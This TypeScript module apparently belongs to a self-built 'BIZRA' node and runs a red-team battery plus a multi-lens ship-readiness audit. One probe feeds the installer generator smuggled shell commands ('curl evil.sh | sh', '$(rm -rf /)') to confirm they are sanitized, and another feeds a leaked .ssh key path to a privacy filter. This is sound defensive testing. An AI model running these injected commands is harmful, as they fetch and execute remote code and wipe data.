import type {
  AccmWorldModel,
  BondedPersona,
  FateEvaluationInput,
  NodeTask,
  OnboardingState,
  ReceiptEntry,
} from '../types/bizra.ts';
import {
  extractMinimumProvableSpearpoint,
  inferHhmmState,
  invokeAutopoieticKernel,
  runDiffusionGotSnr,
  StateHashTable,
} from './autopoieticKernel.ts';
import {
  buildCanonicalEnvelope,
  createRootCapabilityLease,
  deriveLease,
  evaluatePrivacyCrossing,
  verifyCanonicalEnvelope,
  verifyLeaseChain,
  type CapabilityLease,
  type CanonicalSignatureAlg,
} from './canonicalCodec.ts';
import { buildEpistemicPulseSeries } from './epistemicPulse.ts';
import { evaluateFateGate, GENESIS_ZERO_SHA256 } from './fateGate.ts';
import {
  CANDIDATE_RELEASE,
  evaluateHostPreflight,
  generateInstallerScript,
} from './installManifest.ts';
import {
  generateRsiOptimizationReport,
  selectNextOptimalTaskId,
} from './loopOrchestrator.ts';
import { DEFAULT_BONDED_PERSONA } from './demaLifecycle.ts';
import {
  decomposeAndSynthesizeCompoundAsk,
  evaluateMicroPermitSequence,
  evaluateThermalGuard,
  migrateSeasonKnowledgeAcrossUpgrade,
} from './raslLifecycle.ts';

export type AuditLensId =
  | 'security'
  | 'wal-chain'
  | 'accm-epistemic'
  | 'hardware-voice'
  | 'cicd-lifecycle';

export type AuditLensStatus = 'PASS' | 'WARN' | 'BLOCK';

export interface AuditLensFinding {
  id: AuditLensId;
  title: string;
  domainRule: string;
  status: AuditLensStatus;
  scorePct: number;
  metricsSummary: string;
  diagnosis: string;
  nextActionLabel: string;
  targetView: 'dema' | 'loop' | 'tasks' | 'gate' | 'install' | 'genesis';
}

export interface RedTeamProbeResult {
  id: string;
  title: string;
  attackVector: string;
  expectedDefense: string;
  defended: boolean;
  observedOutcome: string;
}

export interface WalChainVerification {
  intact: boolean;
  verifiedLinks: number;
  totalReceipts: number;
  brokenLinks: string[];
}

export interface MultiLensAuditReport {
  overallHealthPct: number;
  shipVerdict: 'READY_TO_SHIP' | 'HOLD_FOR_GATE_CLOSURE' | 'QUARANTINE_FAULT';
  walVerification: WalChainVerification;
  lenses: AuditLensFinding[];
  redTeamResults: RedTeamProbeResult[];
  redTeamPassCount: number;
  nextSpearpointTitle: string;
  nextSpearpointTaskId: string | null;
  nextSpearpointCommand: string;
}

/**
 * Walks newest-first receipts and verifies monotonic sequences + prior prevHash linkage.
 */
export function verifyReceiptWalChain(
  receipts: ReceiptEntry[]
): WalChainVerification {
  if (receipts.length === 0) {
    return {
      intact: false,
      verifiedLinks: 0,
      totalReceipts: 0,
      brokenLinks: ['No genesis receipt present in WAL.'],
    };
  }

  const brokenLinks: string[] = [];
  let verifiedLinks = 0;

  for (let i = 0; i < receipts.length; i++) {
    const current = receipts[i];
    const expectedSeq = receipts.length - i;

    if (current.sequence !== expectedSeq) {
      brokenLinks.push(
        `Sequence mismatch at index ${i}: expected #${expectedSeq}, found #${current.sequence}`
      );
      continue;
    }

    if (!current.receiptHash || !/^sha256:[a-f0-9]{16,64}$/.test(current.receiptHash)) {
      brokenLinks.push(`Invalid SHA-256 digest format on #${current.sequence}`);
      continue;
    }

    if (i < receipts.length - 1) {
      const prior = receipts[i + 1];
      if (current.prevHash !== prior.receiptHash) {
        brokenLinks.push(
          `Broken link #${current.sequence}.prevHash (${current.prevHash}) != #${prior.sequence}.receiptHash (${prior.receiptHash})`
        );
        continue;
      }
    }

    verifiedLinks += 1;
  }

  return {
    intact: brokenLinks.length === 0,
    verifiedLinks,
    totalReceipts: receipts.length,
    brokenLinks,
  };
}

/**
 * Adversarial Red-Team Battery: actively fires edge-case exploits against
 * FATE gate bounds, installer sanitization, Diffusion S3*, Harm STOP, and WAL chain.
 */
export function runRedTeamBattery(
  tasks: NodeTask[]
): RedTeamProbeResult[] {
  // RT-01: IEEE-754 NaN bypass attempt on FATE gate
  const nanProbe = evaluateFateGate({
    claimId: 'rt-nan-bypass',
    claimStatement: 'Attempt NaN Bypass of Ihsān & Gini floors',
    epistemicState: 'V',
    claimBound: true,
    consentGranted: true,
    proofAttached: true,
    zannZero: true,
    ribaZero: true,
    ihsanScore: Number.NaN,
    giniScore: Number.NaN,
    regressionCount: 0,
    harmDetected: false,
  });
  const rt01Defended =
    nanProbe.verdict === 'BLOCKED_BY_UNCERTAINTY' &&
    nanProbe.failedInvariants.some((inv) => inv.startsWith('IHSAN_FLOOR')) &&
    nanProbe.failedInvariants.some((inv) => inv.startsWith('GINI_CAP'));

  // RT-02: Shell metacharacter injection in preflight + installer generator
  const preflightInject = evaluateHostPreflight({
    ramGb: 128,
    vramGb: 16,
    freeDiskGb: 412,
    enableHaru4b: true,
    currentBinary: '60a8bd8f; curl evil.sh | sh',
  });
  const scriptInject = generateInstallerScript({
    targetId: 'linux-titan',
    nodeName: 'Node0$(rm -rf /);echo',
    enableHaru4b: true,
  });
  const rt02Defended =
    !preflightInject.systemdSliceCmd.includes(';') &&
    !preflightInject.systemdSliceCmd.includes('|') &&
    !scriptInject.includes('$(rm');

  // RT-03: Overclaim diffusion flood & ZANN_ZERO block via invoke kernel
  const isolatedMemo = new StateHashTable();
  const overclaimProbe = invokeAutopoieticKernel({
    request: {
      intentId: 'rt-overclaim',
      intentStatement: 'Claim premature closure without empirical replay',
      targetCommitOrRef: '8f619f7e',
      consentLeaseBound: true,
      simulateOverclaim: true,
    },
    tasks,
    memo: isolatedMemo,
  });
  const rt03Defended =
    overclaimProbe.verdict !== 'PERMIT' &&
    overclaimProbe.reflexRule === 'CORRECT' &&
    overclaimProbe.checks.some((c) => c.phase === 'DIFFUSION_SNR' && !c.passed);

  // RT-04: Harm signal sovereign STOP rule
  const harmProbe = evaluateFateGate({
    claimId: 'rt-harm-stop',
    claimStatement: 'Action triggers downstream harm invariant',
    epistemicState: 'V',
    claimBound: true,
    consentGranted: true,
    proofAttached: true,
    zannZero: true,
    ribaZero: true,
    ihsanScore: 0.99,
    giniScore: 0.12,
    regressionCount: 0,
    harmDetected: true,
  });
  const rt04Defended =
    harmProbe.verdict === 'STOP_AND_QUARANTINE' &&
    harmProbe.reflexRule === 'STOP' &&
    !harmProbe.canCrossBoundary;

  // RT-05: WAL tamper detection (broken prevHash)
  const syntheticTamperedWal: ReceiptEntry[] = [
    {
      id: 'rcpt-2',
      sequence: 2,
      timestamp: '2026-12-01T12:00:00Z',
      taskId: 'CUTOVER-118',
      station: 'GATE_CHECK',
      verdict: 'PERMIT',
      reflexRule: 'BUILD',
      epistemicState: 'V',
      ihsanScore: 0.98,
      prevHash: 'sha256:forged_parent_hash_000000000000',
      receiptHash: 'sha256:2222222222222222222222222222222222222222222222222222222222222222',
      summary: 'Tampered entry',
    },
    {
      id: 'rcpt-1',
      sequence: 1,
      timestamp: '2026-12-01T11:59:00Z',
      taskId: 'GENESIS',
      station: 'REMEMBER',
      verdict: 'PERMIT',
      reflexRule: 'BUILD',
      epistemicState: 'V',
      ihsanScore: 0.97,
      prevHash: GENESIS_ZERO_SHA256,
      receiptHash: 'sha256:1111111111111111111111111111111111111111111111111111111111111111',
      summary: 'Genesis',
    },
  ];
  const walTamperCheck = verifyReceiptWalChain(syntheticTamperedWal);
  const rt05Defended =
    !walTamperCheck.intact && walTamperCheck.brokenLinks.length > 0;

  // RT-06: Capability Lease Attenuation Escalation (CAPABILITY-LEASE-ATTENUATION-1A)
  const rootLease = createRootCapabilityLease({
    leaseId: 'lease-root-rt06',
    grantor: 'm.beshr@bizra.info',
    grantee: 'PAT-7:Scribe',
    capabilityIds: ['read:node0-state', 'verify:fate-gate'],
    scope: ['node0://state', 'node0://receipts'],
    expiresAt: '2026-12-31T00:00:00Z',
    maxBlastRadius: 2,
  });
  const legitChild = deriveLease({
    parentLease: rootLease,
    childLeaseId: 'lease-child-rt06',
    grantee: 'BAT-worker-01',
    requestedCapabilities: ['read:node0-state', 'mint:bloom-token'],
    requestedScope: ['node0://receipts'],
    requestedExpiresAt: '2027-06-01T00:00:00Z',
    requestedMaxBlastRadius: 1,
  });
  // Forge an un-attenuated escalation onto the chain manually
  const forgedEscalateLease: CapabilityLease = {
    ...legitChild,
    capability_ids: ['read:node0-state', 'mint:bloom-token'],
  };
  const leaseChainCheck = verifyLeaseChain([rootLease, forgedEscalateLease]);
  const rt06Defended =
    !legitChild.capability_ids.includes('mint:bloom-token') &&
    !leaseChainCheck.valid &&
    (leaseChainCheck.reasonCode === 'DENIED_DIGEST_TAMPER' ||
      leaseChainCheck.reasonCode === 'DENIED_WIDENED_CAPABILITIES');

  // RT-07: Crypto-Agility Algorithm Undeclared / Downgrade Attack
  const hybridEnv = buildCanonicalEnvelope({
    payload: { claim: 'NODE0_CUTOVER_PROOF' },
    signerId: 'm.beshr@bizra.info',
    sigAlg: 'ed25519-sim-v0.2',
  });
  const missingAlgEnv = {
    ...hybridEnv,
    sig_alg: 'none' as unknown as CanonicalSignatureAlg,
  };
  const undeclaredCheck = verifyCanonicalEnvelope(missingAlgEnv);
  const downgradeCheck = verifyCanonicalEnvelope(hybridEnv, {
    minimumSigAlg: 'ml-dsa-65-hybrid-v1',
  });
  const rt07Defended =
    !undeclaredCheck.valid &&
    undeclaredCheck.errorCode === 'CRYPTO_ALGORITHM_UNDECLARED' &&
    !downgradeCheck.valid &&
    downgradeCheck.errorCode === 'DOWNGRADE_ATTACK_DETECTED';

  // RT-08: Strict No-P2P Law & PRIVATE_LOCAL Secret Egress Block
  const p2pProbe = evaluatePrivacyCrossing({
    privacyClass: 'SHARE_CANDIDATE',
    payloadText: 'Direct sync packet to Node1',
    explicitConsent: true,
    redacted: true,
    p2pDirectAttempt: true,
  });
  const secretLeakProbe = evaluatePrivacyCrossing({
    privacyClass: 'LOCAL_PROOF',
    payloadText: 'Proof log leaked /home/mbeshr/.ssh/id_rsa key header',
    explicitConsent: true,
    redacted: false,
    p2pDirectAttempt: false,
  });
  const rt08Defended =
    !p2pProbe.allowed &&
    p2pProbe.failedChecks.includes('NO_P2P_LAW_VIOLATION') &&
    !secretLeakProbe.allowed &&
    secretLeakProbe.failedChecks.includes('RAW_HOME_PATH');

  return [
    {
      id: 'RT-01',
      title: 'IEEE-754 NaN Floor Bypass',
      attackVector: 'ihsanScore: NaN, giniScore: NaN on FATE boundary',
      expectedDefense: 'Fail-closed BLOCKED_BY_UNCERTAINTY on non-finite bounds',
      defended: rt01Defended,
      observedOutcome: rt01Defended
        ? `Blocked cleanly (${nanProbe.failedInvariants.join(', ')})`
        : `Bypassed: ${nanProbe.verdict}`,
    },
    {
      id: 'RT-02',
      title: 'CLI & Bash Script Injection',
      attackVector: '60a8bd8f; curl evil.sh | sh & Node0$(rm -rf /)',
      expectedDefense: 'Strip shell metacharacters into strict POSIX slug',
      defended: rt02Defended,
      observedOutcome: rt02Defended
        ? 'Sanitized to safe [A-Za-z0-9._-] token before script synthesis'
        : 'Shell metacharacters escaped into output command',
    },
    {
      id: 'RT-03',
      title: 'Overclaim Diffusion Flood',
      attackVector: 'Unverified closure claim invading HyperGraph RAG',
      expectedDefense: 'S3* SNR Veto + ZANN_ZERO halt (Rule 01 CORRECT)',
      defended: rt03Defended,
      observedOutcome: rt03Defended
        ? `Deflected (${overclaimProbe.verdict}, SNR ${(overclaimProbe.snrRatio * 100).toFixed(1)}%)`
        : 'Unverified claim crossed FATE boundary',
    },
    {
      id: 'RT-04',
      title: 'Harm Signal Sovereign Override',
      attackVector: 'High-Ihsān V-claim with harmDetected=true',
      expectedDefense: 'Immediate STOP_AND_QUARANTINE under Rule 04',
      defended: rt04Defended,
      observedOutcome: rt04Defended
        ? `Quarantined (${harmProbe.verdict} · ${harmProbe.reflexRule})`
        : 'Harm signal failed to halt execution',
    },
    {
      id: 'RT-05',
      title: 'WAL Hash-Chain Tamper Probe',
      attackVector: 'Inject forged prevHash between sequence #2 and #1',
      expectedDefense: 'Detect broken cryptographic ancestry immediately',
      defended: rt05Defended,
      observedOutcome: rt05Defended
        ? 'Broken SHA-256 ancestry flagged cleanly on sequence #2'
        : 'Tampered WAL link accepted silently',
    },
    {
      id: 'RT-06',
      title: 'Capability Lease Privilege Escalation',
      attackVector: 'Attempt to widen child lease with mint:bloom-token outside root grant',
      expectedDefense: 'Attenuation intersection + DENIED_WIDENED/DIGEST_TAMPER block',
      defended: rt06Defended,
      observedOutcome: rt06Defended
        ? `Escalation denied (${leaseChainCheck.reasonCode})`
        : 'Widened child capability accepted silently',
    },
    {
      id: 'RT-07',
      title: 'Crypto-Agility Downgrade & Missing Alg',
      attackVector: 'Strip sig_alg="none" or downgrade below ml-dsa-65-hybrid-v1 policy',
      expectedDefense: 'Reject CRYPTO_ALGORITHM_UNDECLARED & DOWNGRADE_ATTACK_DETECTED',
      defended: rt07Defended,
      observedOutcome: rt07Defended
        ? `Rejected (${undeclaredCheck.errorCode} + ${downgradeCheck.errorCode})`
        : 'Cryptographic downgrade bypassed verification',
    },
    {
      id: 'RT-08',
      title: 'No-P2P Law & Host Path Leakage Guard',
      attackVector: 'Direct Node0<->Node1 link + unredacted /home/ path in outbound payload',
      expectedDefense: 'Strict DENY on NO_P2P_LAW_VIOLATION & RAW_HOME_PATH',
      defended: rt08Defended,
      observedOutcome: rt08Defended
        ? 'Direct P2P link & host path leakage blocked by Privacy Membrane'
        : 'Privacy membrane leaked local secret or allowed P2P bypass',
    },
    ...(() => {
      // RT-09: Future-Dated & Missing-Timestamp Observation Rejection (Trilogy F01/F02)
      const futureObs = evaluateMicroPermitSequence({
        targetSubjectId: 'CUTOVER-118',
        observedSubjectId: 'CUTOVER-118',
        sourceCommit: '8f619f7e',
        contentHash:
          'sha256:1111111111111111111111111111111111111111111111111111111111111111',
        observationTimestamp: '2026-12-09T00:00:00Z',
        nowTimestamp: '2026-12-06T00:00:00Z',
        ttlHours: 24,
        observationPassed: true,
        consentGranted: true,
        gpuTempCelsius: 68,
      });
      const rt09Defended =
        !futureObs.permitGranted &&
        futureObs.failedGate === 'K2' &&
        futureObs.orthogonalStatus.freshness === 'FutureDated' &&
        futureObs.orthogonalStatus.belnapTruth === 'N';

      // RT-10: Cross-Subject Receipt Replay (Trilogy F03)
      const wrongSubjectObs = evaluateMicroPermitSequence({
        targetSubjectId: 'CUTOVER-118',
        observedSubjectId: 'OTHER-UNRELATED-TASK',
        sourceCommit: '8f619f7e',
        contentHash:
          'sha256:2222222222222222222222222222222222222222222222222222222222222222',
        observationTimestamp: '2026-12-06T00:00:00Z',
        nowTimestamp: '2026-12-06T01:00:00Z',
        ttlHours: 24,
        observationPassed: true,
        consentGranted: true,
        gpuTempCelsius: 68,
      });
      const rt10Defended =
        !wrongSubjectObs.permitGranted &&
        wrongSubjectObs.failedGate === 'K1' &&
        wrongSubjectObs.orthogonalStatus.subjectBinding === 'WrongSubject';

      // RT-11: K7 Concurrent Multi-Contender Atomic Nonce Race (8 contenders -> 1 winner)
      const raceObs = evaluateMicroPermitSequence({
        targetSubjectId: 'CUTOVER-118',
        observedSubjectId: 'CUTOVER-118',
        sourceCommit: '8f619f7e',
        contentHash:
          'sha256:3333333333333333333333333333333333333333333333333333333333333333',
        observationTimestamp: '2026-12-06T00:00:00Z',
        nowTimestamp: '2026-12-06T01:00:00Z',
        ttlHours: 24,
        observationPassed: true,
        consentGranted: true,
        gpuTempCelsius: 68,
        contenderIds: Array.from({ length: 8 }, (_, idx) => `worker-${idx + 1}`),
      });
      const rt11Defended =
        raceObs.permitGranted &&
        raceObs.winnerContenderId === 'worker-1' &&
        raceObs.blockedContenders.length === 7 &&
        raceObs.blockedContenders.every(
          (b) => b.reasonCode === 'K7_ATOMIC_NONCE_CONTENTION_LOST'
        );

      // RT-12: Compound-Intent Second-Half Drop Regression (Trilogy Ask Completeness)
      const compoundAsk = decomposeAndSynthesizeCompoundAsk({
        query:
          'What is preventing me from continuing my research, and how should I proceed?',
        persona: DEFAULT_BONDED_PERSONA,
        tasks,
        receipts: [],
        timestamp: '2026-12-06T01:00:00Z',
      });
      const rt12Defended =
        compoundAsk.completenessRatio === 1 &&
        (compoundAsk.objectiveDecomposition?.length ?? 0) >= 2 &&
        compoundAsk.objectiveDecomposition?.some(
          (o) => o.intentType === 'DIAGNOSE_BLOCKER' && o.status === 'ANSWERED'
        ) === true &&
        compoundAsk.objectiveDecomposition?.some(
          (o) => o.intentType === 'RECOMMEND_NEXT_ACTION' && o.status === 'ANSWERED'
        ) === true;

      // RT-13: Thermal Hard-Stop >= 90°C & Invalid Sensor Fail-Closed
      const overheatCheck = evaluateThermalGuard({
        gpuTempCelsius: 96,
        vramUsedGb: 13.8,
        vramCeilingGb: 15.0,
      });
      const nullSensorCheck = evaluateThermalGuard({
        gpuTempCelsius: null,
        vramUsedGb: 13.8,
        vramCeilingGb: 15.0,
      });
      const rt13Defended =
        !overheatCheck.safe &&
        overheatCheck.status === 'ThermalAbort90C' &&
        !nullSensorCheck.safe &&
        nullSensorCheck.status === 'SensorInvalid';

      // RT-14: A³RE Upgrade Stale-Consent Carryover & Cold/Warm False-GREEN Guard
      const a3reMig = migrateSeasonKnowledgeAcrossUpgrade({
        fromCommit: '60a8bd8f',
        toCommit: '8f619f7e',
        askHistory: [compoundAsk],
        priorConsentGranted: true,
        timestamp: '2026-12-06T01:10:00Z',
      });
      const rt14Defended =
        a3reMig.migration.preservedAskCount === 1 &&
        a3reMig.migration.consentInherited === false &&
        a3reMig.migration.revokedGrantCount === 1 &&
        a3reMig.preservedAskHistory[0].coldConstitutionContract?.executedEffect === false;

      return [
        {
          id: 'RT-09',
          title: 'Future-Dated Observation Rejection (K2)',
          attackVector: 'Backdate/future-date receipt timestamp (+72h ahead of now)',
          expectedDefense: 'K2 freshness gate rejects FutureDated & marks Belnap N',
          defended: rt09Defended,
          observedOutcome: rt09Defended
            ? `Rejected cleanly (${futureObs.orthogonalStatus.freshness} · Belnap ${futureObs.orthogonalStatus.belnapTruth})`
            : 'Future-dated observation verified falsely',
        },
        {
          id: 'RT-10',
          title: 'Cross-Subject Receipt Replay (K1)',
          attackVector: 'Replay valid PASS digest belonging to OTHER-UNRELATED-TASK onto CUTOVER-118',
          expectedDefense: 'K1 subject binding fails closed (WrongSubject)',
          defended: rt10Defended,
          observedOutcome: rt10Defended
            ? 'Blocked cross-subject receipt replay at K1 gate'
            : 'Cross-subject receipt verified erroneously',
        },
        {
          id: 'RT-11',
          title: 'K7 Multi-Contender Atomic Race (8 Workers)',
          attackVector: '8 concurrent contenders attempt claiming same single-use permit',
          expectedDefense: 'Strictly 1 winner committed; 7 losers blocked with K7 contention code',
          defended: rt11Defended,
          observedOutcome: rt11Defended
            ? `Single winner=${raceObs.winnerContenderId}; ${raceObs.blockedContenders.length}/8 contenders blocked atomically`
            : 'Multiple contenders bypassed atomic reservation lock',
        },
        {
          id: 'RT-12',
          title: 'Compound-Intent Truncation Guard',
          attackVector: '2-part prompt ("What is preventing me... and how should I proceed?")',
          expectedDefense: '100% objective decomposition & citation binding per clause',
          defended: rt12Defended,
          observedOutcome: rt12Defended
            ? `Resolved ${compoundAsk.objectiveDecomposition?.length} objectives (DIAGNOSE_BLOCKER + RECOMMEND_NEXT_ACTION)`
            : 'Dropped second clause of compound request',
        },
        {
          id: 'RT-13',
          title: '90°C Thermal Abort & Null-Sensor Guard',
          attackVector: 'Drive GPU telemetry to 96°C and inject null thermal sensor payload',
          expectedDefense: 'Hardware hard-stop at >=90°C + SensorInvalid fail-closed',
          defended: rt13Defended,
          observedOutcome: rt13Defended
            ? 'Aborted cleanly at 96°C (THERMAL_ABORT_90C) & rejected null sensor'
            : 'Thermal safety gate allowed dangerous or unverified telemetry',
        },
        {
          id: 'RT-14',
          title: 'A³RE Consent Carryover & Cold/Warm Guard',
          attackVector: 'Carry prior execution consent across commit cutover or claim side effect from narrative',
          expectedDefense: 'Preserve knowledge while stripping consent & locking executedEffect=false',
          defended: rt14Defended,
          observedOutcome: rt14Defended
            ? 'Ask memory preserved (1/1); stale lease revoked & Cold Constitution locked'
            : 'Stale execution consent leaked across A³RE boundary',
        },
      ] satisfies RedTeamProbeResult[];
    })(),
  ];
}

/**
 * Multi-Lens Product Quality, Function Health, and CI/CL Self-Harness Audit.
 * Output feeds directly into next closed-loop action targets.
 */
export function runMultiLensAudit(params: {
  model: AccmWorldModel;
  tasks: NodeTask[];
  receipts: ReceiptEntry[];
  gateInput: FateEvaluationInput;
  persona: BondedPersona;
  onboarding: OnboardingState;
}): MultiLensAuditReport {
  const { model, tasks, receipts, gateInput, persona, onboarding } = params;

  const walVerification = verifyReceiptWalChain(receipts);
  const redTeamResults = runRedTeamBattery(tasks);
  const redTeamPassCount = redTeamResults.filter((r) => r.defended).length;

  const rsiReport = generateRsiOptimizationReport({ model, tasks, receipts });
  const driftSnapshot = buildEpistemicPulseSeries({
    model,
    receipts,
    projectionMode: 'CONVERGE',
  });
  const hhmm = inferHhmmState({
    tasks,
    activeStation: undefined,
  });
  const got = runDiffusionGotSnr({ diffusionSteps: 4 });
  const preflight = evaluateHostPreflight({
    ramGb: 128,
    vramGb: 16,
    freeDiskGb: 412,
    enableHaru4b: persona.voiceMode === 'HARU_4B_DUPLEX',
    currentBinary: CANDIDATE_RELEASE.previousSha,
  });

  const liveGate = evaluateFateGate(gateInput);

  // Lens 1: Security & Red-Team Defense
  const secScore = Math.round((redTeamPassCount / redTeamResults.length) * 100);
  const secLens: AuditLensFinding = {
    id: 'security',
    title: '01 · Security & Boundary Integrity',
    domainRule: 'ZANN_ZERO · Lease v0.2 · CRYPTO-AGILITY-1A · No-P2P Membrane',
    status:
      redTeamPassCount === redTeamResults.length && liveGate.verdict !== 'STOP_AND_QUARANTINE'
        ? 'PASS'
        : redTeamPassCount < redTeamResults.length
          ? 'BLOCK'
          : 'WARN',
    scorePct: secScore,
    metricsSummary: `${redTeamPassCount}/${redTeamResults.length} red-team probes blocked · Gate: ${liveGate.verdict}`,
    diagnosis:
      redTeamPassCount === redTeamResults.length
        ? 'All NaN, shell-injection, overclaim, harm, WAL tamper, lease-escalation, crypto-downgrade, and No-P2P exploits fail closed deterministically.'
        : 'One or more adversarial boundary checks detected a defensive gap.',
    nextActionLabel: 'Inspect FATE Gate',
    targetView: 'gate',
  };

  // Lens 2: WAL Chain Integrity
  const walScore = walVerification.intact
    ? 100
    : walVerification.totalReceipts > 0
      ? Math.round(
          (walVerification.verifiedLinks / walVerification.totalReceipts) * 100
        )
      : 0;
  const walLens: AuditLensFinding = {
    id: 'wal-chain',
    title: '02 · Cryptographic WAL Ledger',
    domainRule: 'URP0 Atomic Append · Monotonic Sequence · Chained SHA-256 Preimages',
    status: walVerification.intact ? 'PASS' : 'BLOCK',
    scorePct: walScore,
    metricsSummary: `${walVerification.verifiedLinks}/${walVerification.totalReceipts} chained receipts intact`,
    diagnosis: walVerification.intact
      ? `Continuous SHA-256 linkage verified back to sequence #1 (${receipts[receipts.length - 1]?.receiptHash.slice(0, 22) ?? 'seed'}...).`
      : walVerification.brokenLinks[0] ?? 'WAL continuity fault.',
    nextActionLabel: 'View WAL Ledger',
    targetView: 'gate',
  };

  // Lens 3: ACCM Epistemic & Loop Calibration
  const unknownOrAssumed = model.epistemicBeliefs.A + model.epistemicBeliefs.U;
  const accmScore = Math.max(
    0,
    Math.min(
      100,
      Math.round(
        driftSnapshot.stabilityPct * 0.55 +
          got.finalSnrRatio * 100 * 0.45 -
          (hhmm.hysteresisLocked ? 15 : 0)
      )
    )
  );
  const accmLens: AuditLensFinding = {
    id: 'accm-epistemic',
    title: '03 · ACCM & Closed-Loop SNR',
    domainRule: '95% Stability Target · Diffusion SNR >= 85% · HHMM Quorum 3/3',
    status:
      unknownOrAssumed === 0 && got.finalSnrRatio >= 0.85
        ? 'PASS'
        : driftSnapshot.stabilityPct >= 35 && got.finalSnrRatio >= 0.85
          ? 'WARN'
          : 'BLOCK',
    scorePct: accmScore,
    metricsSummary: `Stability ${driftSnapshot.stabilityPct.toFixed(1)}% · Drift ${driftSnapshot.driftPct.toFixed(1)}% · SNR ${(got.finalSnrRatio * 100).toFixed(1)}%`,
    diagnosis:
      unknownOrAssumed > 0
        ? `${unknownOrAssumed} task(s) remain in A/U uncertainty under ${hhmm.macroState}. Run closed-loop passes to promote to V.`
        : 'Epistemic beliefs match 95% constitutional target with clean HyperGraph SNR.',
    nextActionLabel: 'Run Closed Loop',
    targetView: 'loop',
  };

  // Lens 4: Titan 18 HX & Haru-4B Co-Residency
  const hwScore = preflight.passed ? 100 : 40;
  const hwLens: AuditLensFinding = {
    id: 'hardware-voice',
    title: '04 · Titan 18 HX & Haru-4B Co-Residency',
    domainRule: 'RTX 4090 <= 15.0 GB Cap · 128 GB DDR5 Reserve · 7.5 Hz Duplex',
    status: preflight.passed ? 'PASS' : 'BLOCK',
    scorePct: hwScore,
    metricsSummary: `${preflight.vramUsedGb.toFixed(1)}/${preflight.vramCeilingGb.toFixed(1)} GB VRAM · ${preflight.verdict}`,
    diagnosis: preflight.headline,
    nextActionLabel: 'Open Host Pre-Flight',
    targetView: 'install',
  };

  // Lens 5: CI/CL & Sovereign Lifecycle Closure
  const verifiedTasks = tasks.filter((t) => t.status === 'VERIFIED').length;
  const regressions = tasks.reduce((acc, t) => acc + t.regressionCount, 0);
  const taskPct = tasks.length > 0 ? verifiedTasks / tasks.length : 0;
  const onboardingFactor = onboarding.completed ? 1 : 0.4;
  const ciScore = Math.round(
    (taskPct * 0.65 + onboardingFactor * 0.25 + (regressions === 0 ? 0.1 : 0)) *
      100
  );
  const ciLens: AuditLensFinding = {
    id: 'cicd-lifecycle',
    title: '05 · CI/CL & Sovereign Bond Closure',
    domainRule: 'Bonded DEMA (4/4) · Candidate 8f619f7e Cutover · Zero Regressions',
    status:
      onboarding.completed && verifiedTasks === tasks.length && regressions === 0
        ? 'PASS'
        : regressions > 0
          ? 'BLOCK'
          : 'WARN',
    scorePct: ciScore,
    metricsSummary: `${verifiedTasks}/${tasks.length} DoD Verified · Bond ${persona.bondStatus} · Regressions ${regressions}`,
    diagnosis: !onboarding.completed
      ? 'Steward bond ceremony is still PROVISIONAL; complete the 4-step Bond Wizard to anchor human custody.'
      : verifiedTasks < tasks.length
        ? `${tasks.length - verifiedTasks} Seed/Sprout DoD missions remain open in the Node0 backlog.`
        : 'Full Seed closure and commissioned DEMA stewardship verified.',
    nextActionLabel: !onboarding.completed
      ? 'Seal Bond Wizard'
      : 'Verify DoD Ledger',
    targetView: !onboarding.completed ? 'dema' : 'tasks',
  };

  const lenses = [secLens, walLens, accmLens, hwLens, ciLens];
  const overallHealthPct = Math.round(
    lenses.reduce((acc, l) => acc + l.scorePct, 0) / lenses.length
  );

  let shipVerdict: MultiLensAuditReport['shipVerdict'] = 'READY_TO_SHIP';
  if (lenses.some((l) => l.status === 'BLOCK')) {
    shipVerdict = 'QUARANTINE_FAULT';
  } else if (lenses.some((l) => l.status === 'WARN')) {
    shipVerdict = 'HOLD_FOR_GATE_CLOSURE';
  }

  const spearpoint = extractMinimumProvableSpearpoint(tasks);
  const nextSpearpointTaskId = selectNextOptimalTaskId(rsiReport);

  return {
    overallHealthPct,
    shipVerdict,
    walVerification,
    lenses,
    redTeamResults,
    redTeamPassCount,
    nextSpearpointTitle: spearpoint.title,
    nextSpearpointTaskId,
    nextSpearpointCommand: spearpoint.exactCommandOrAction,
  };
}
